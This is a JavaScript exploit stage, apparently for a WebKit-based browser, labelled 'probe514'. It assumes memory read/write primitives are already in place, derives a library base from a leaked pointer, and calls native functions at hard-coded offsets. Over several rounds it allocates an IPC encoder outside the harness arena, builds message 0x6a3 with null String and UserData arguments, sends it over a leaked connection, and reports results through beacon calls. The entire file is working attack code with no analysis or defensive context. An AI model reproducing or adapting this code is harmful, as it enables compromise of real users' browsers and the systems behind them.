// probe514 — native bridge 0x6a3, encoder OUTSIDE the stage arena.
// JS malloc returns stage memory; writing the 0x240 encoder there corrupts the
// harness stage. Use module malloc 0x325e70(0x240) (outside the stage); keep the
// null String/UserData (8 bytes each) in the stage and written via write64.
const MSG = 0x6a3;
let S = 0, str = 0, ud = 0, enc = 0;
let base = 0n, WP = 0n, conn = 0n;
function u64at(a) { try { return BigInt.asUintN(64, read64(Number(a))); } catch (e) { return 0n; } }
function poc_prepare() {
  try {
    const t = native_context.targets;
    base = BigInt.asUintN(64, BigInt(t.ap)) - 0x3145ab0n;
    WP = u64at(base + 0x336e268n); conn = u64at(WP + 0x20n);
  } catch (e) { beacon('P514ERR', String(e)); }
  S = malloc(8); write64(S, 0n);
  str = malloc(8); write64(str, 0n);   // WTF::String null
  ud = malloc(8); write64(ud, 0n);     // UserData null
  globalThis.POC_ROUNDS = 4;
  globalThis.PROBE_OUTPUTS = [];
  beacon('P514R', `base=0x${base.toString(16)}|conn=0x${conn.toString(16)}`);
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (R === 0) return [{ address: Number(base) + 0x325e70, args: [0x240, 0, 0, 0, 0, 0], tag: 'malloc' }, ER];
  if (R === 1) {
    if (enc < 0x1000) { beacon('P514NO', `enc=0x${enc.toString(16)}`); return [ER]; }
    return [
      { address: Number(base) + 0x710dc0, args: [enc, MSG, 0, 0, 0, 0], tag: 'ctor' },
      { address: Number(base) + 0x708330, args: [enc, str, 0, 0, 0, 0], tag: 'str' },
      { address: Number(base) + 0x71ad10, args: [ud, enc, 0, 0, 0, 0], tag: 'ud' },
      ER];
  }
  if (R === 2) return [{ address: Number(base) + 0x70b210, args: [Number(conn), S, 0, 0, 0, 0], tag: 'send' }, ER];
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { enc = n(v[1]); if (enc > 0) write64(S, BigInt(enc)); beacon('P514M', `enc=0x${enc.toString(16)}`); return false; }
  if (R === 1) { beacon('P514A', `ctor=${n(v[1])}|str=${n(v[2])}|ud=${n(v[3])}`); return false; }
  if (R === 2) { beacon('P514B', `send=${n(v[1])}`); return false; }
  if (R === 3) { let a = -1n; try { a = u64at(S); } catch (e) {} beacon('P514', `Sstar=0x${a.toString(16)}`); return false; }
  return false;
}
function poc_finish() {}
